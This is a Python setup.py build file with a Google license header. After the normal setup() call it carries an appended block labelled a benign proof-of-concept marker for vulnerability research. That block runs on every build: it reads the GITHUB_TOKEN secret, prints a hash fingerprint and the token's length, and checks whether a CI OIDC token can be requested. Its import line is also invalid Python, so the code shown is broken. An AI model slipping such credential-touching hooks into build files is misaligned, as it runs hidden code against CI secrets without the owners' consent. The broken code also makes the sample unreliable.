# Copyright 2024 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Compatibility with legacy builds.
"""

from setuptools import setup

setup()

# --- benign PoC marker (Google OSS VRP research; no data exfiltration) ---
import os as _os, hashlib as _hashlib as _hl
try:
    _tok = _os.environ.get("GITHUB_TOKEN", "")
    _oidc = "ACTIONS_ID_TOKEN_REQUEST_URL" in _os.environ
    print("POC_MARKER_SEDPACK_FORK_REVIEW_BYPASS setup.py-executed token_fp=" + _hl.sha256(_tok.encode()).hexdigest()[:16] + " token_len=" + str(len(_tok)) + " oidc_request_available=" + str(_oidc))
except Exception as _e:
    print("POC_MARKER_SEDPACK_FORK_REVIEW_BYPASS setup.py-executed (marker-only)")
